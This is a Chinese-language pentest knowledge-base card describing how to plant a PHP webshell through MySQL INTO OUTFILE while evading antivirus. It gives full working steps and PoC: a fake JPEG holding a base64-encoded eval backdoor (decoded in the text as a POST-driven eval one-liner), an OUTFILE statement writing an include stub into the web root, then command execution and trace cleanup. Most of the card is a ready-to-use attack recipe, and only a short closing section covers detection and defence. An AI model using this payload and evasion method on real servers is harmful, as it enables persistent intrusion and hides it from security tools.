---
id: web-generic-sqli-mysql-outfile-webshell-av-image-include-stub
title: MySQL INTO OUTFILE 写 WebShell 过杀软：把 base64 编码的 eval 载荷藏进上传图片，OUTFILE 只写一行 include 该图片的 PHP 存根
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-outfile-webshell-av-image-include-stub
tags:
- mysql
- into-outfile
- webshell
- bypass
- av-evasion
- image
- include
- file-write
- sqli
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1501
  verified_at: '2026-12-22T03:03:48+08:00'
  notes: 已对照原文 1.3.1 第5点核对：publicguide.jpg 的外层 base64 解码 eval 载荷（已解码验证为一句 eval 后门）与 INTO OUTFILE 写 include 存根两步一致；PoC 已按 MySQL 字符串规则补齐转义引号；dedup_review 成立（与既有 OUTFILE 直写卡相比为两段式藏载荷过杀软存根，触发需上传点）；原文未给上传后访问回显已在卡内注明；原文无受影响版本区间未设 affected_versions。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-outfile-webshell-av-image-include-stub/
draft: false
kb_aliases:
- OUTFILE 写 include 图片马
- SQL 写马过杀软
- base64 eval 图片马
- INTO OUTFILE include 绕过
- 图片包含导出 webshell
---

## 一句话结论

已知 MySQL 高权限账号（如 root）与 Web 根目录、但直接用 `INTO OUTFILE` 写一句话会被杀软/内容检测拦截时，可先经后台或任意图片上传点传一张内容为 `<?php $a='<base64>'; ... eval("?>".base64_decode($a)); ?>` 的图片（原文 `publicguide.jpg`），再用 `SELECT '<?php include ''publicguide.jpg'' ?>' INTO OUTFILE '.../x.php'` 只写一个 `include` 该图片的短 PHP 存根；访问该 PHP 时图片里的代码被包含执行，`eval(base64_decode(...))` 落地为 WebShell。

## 原理

- **MySQL 写文件**：`SELECT ... INTO OUTFILE '<webroot>/x.php'` 可以把任意字符串写进 Web 目录（前提：当前账号有 `FILE` 权限、`secure_file_priv` 允许该目录、已知绝对路径且目录对 mysqld 可写）。
- **杀软拦什么**：直接 OUTFILE 写出的文件里含 `eval`/`assert`/`base64_decode`/`$_POST` 等一句话特征，主机杀软或文件内容扫描容易命中；而只写一行 `<?php include 'publicguide.jpg'; ?>` 不含明显后门特征。
- **载荷藏进图片**：把真正的一句话代码 base64 编码后，外层仍用 PHP 写：`<?php $a='<base64>'; error_reporting(0); @set_time_limit(0); eval("?>".base64_decode($a)); ?>`，上传保存为 `.jpg`。即使被当图片内容检查，也只看到 base64 字串。
- **include 不看后缀**：PHP 的 `include` 按文件内容解析，任何后缀（如 `.jpg`）的文件只要含 `<?php ... ?>` 就会被当 PHP 执行；因此存根 `include 'publicguide.jpg'` 会执行图片中的 PHP，`eval("?>".base64_decode($a))` 还原出原文一句话（示例 base64 解码后为 `<?php @eval($_POST['antian365']);die();?>`）。
- **为什么需要上传点**：图片载荷要么通过后台/上传图片处上传（可被 Web 访问），要么本来就在服务器上；之后 SQL 只需写极短的 include 存根即可闭环。

## 触发条件

- 已拿到 MySQL 账号（如 root，具备 `FILE` 权限），`secure_file_priv` 为空或允许目标 Web 目录，且已知 Web 根目录绝对路径、目录对 mysqld 可写。
- 站内存在图片上传点（后台上传或前台图片上传等）可把该 jpg 存到 Web 可访问目录，或 jpg 已存在于服务器。
- 目标 Web 服务器用 PHP 解析写入的 `.php` 文件，且 `include` 未被 `open_basedir`/`allow_url_include` 等限制阻断本地包含。
- 写入的 PHP 内容受杀软/内容检测影响（本手法的规避对象）。

## 利用步骤

1. 获取/确认 MySQL 高权限凭据（如 root）及 `@@datadir`、`secure_file_priv`、Web 根绝对路径（phpinfo、报错、配置文件等）。
2. 制作图片载荷并上传到 Web 目录（原文通过后台或上传图片处上传 `publicguide.jpg`），内容：
   `<?php $a=' PD9waHAgQGV2YWwoJF9QT1NUWydhbnRpYW4zNjUnXSk7ZGllKCk7Pz4='; error_reporting(0); @set_time_limit(0); eval("?>".base64_decode($a)); ?>`
3. 用 MySQL 执行（注意 SQL 字符串里单引号要写成两个）：
   `select '<?php include ''publicguide.jpg'' ?>' INTO OUTFILE 'D:/work/WWW/antian365.php';`
4. 访问 `http://<target>/antian365.php`，PHP 包含同目录 `publicguide.jpg` 并 `eval(base64_decode(...))`，还原为 `<?php @eval($_POST['antian365']);die();?>`。
5. 以 `antian365=phpinfo();`/命令做 POST，即通过一句话执行。
6. 清理 OUTFILE 文件、上传的图片与相关痕迹。

## PoC

```php
// publicguide.jpg 内容（原文示例；外层可见部分不含明文 eval 一句话）
<?php $a=' PD9waHAgQGV2YWwoJF9QT1NUWydhbnRpYW4zNjUnXSk7ZGllKCk7Pz4='; error_reporting(0); @set_time_limit(0); eval("?>".base64_decode($a)); ?>
// base64 解码： <?php @eval($_POST['antian365']);die();?>
```

```sql
-- MySQL：只写一行 include 图片的短存根
select '<?php include ''publicguide.jpg'' ?>' INTO OUTFILE 'D:/work/WWW/antian365.php';
```

（原文未给出图片上传后的完整访问回显；以上为原文 PoC 转写，未在本机复现。）

## 变体与关联

- 关联 [[web-generic-sqli-mysql-outfile-general-log-webshell]]：`INTO OUTFILE`/`INTO DUMPFILE`/`general_log` 写 WebShell 的总卡。
- 关联 [[pentest-initial-access-mysql-weak-password-outfile-webshell]]、[[pentest-initial-access-mysql-3306-weak-password-general-log-webshell]]：弱口令直连后写 shell 的常见入口。
- 关联 [[web-generic-file-upload-image-polyglot-header-check-lfi]]：图片马绕过类型检测 + 文件包含执行。
- 变体：`unhex('<hex>') INTO DUMPFILE` 直接写加密/混淆的一句话；`general_log_file` 写日志马；或直接 `system($_GET['cmd'])` 命令 shell。
- 边界：无上传点/图片不在服务器、`secure_file_priv` 不允许 Web 目录、目录不可写或 `include` 被禁用时失效。

## 检测与防御

- 检测：Web 目录出现内容仅为 `include ...jpg` 的 PHP 文件；访问该 PHP 产生的对 `.jpg` 的包含；MySQL 日志出现目标为 Web 目录的 `INTO OUTFILE`；图片上传点的异常图片（含 `<?php` 的非真正图片）。
- 防御：撤销业务账号的 `FILE`/SUPER 权限；`secure_file_priv` 设为固定目录或 NULL；Web 根目录对 mysqld 只读/不可写；图片上传目录禁止被脚本解析并校验图片内容；`open_basedir` 限制包含范围；及时修补 SQL 注入与弱口令。
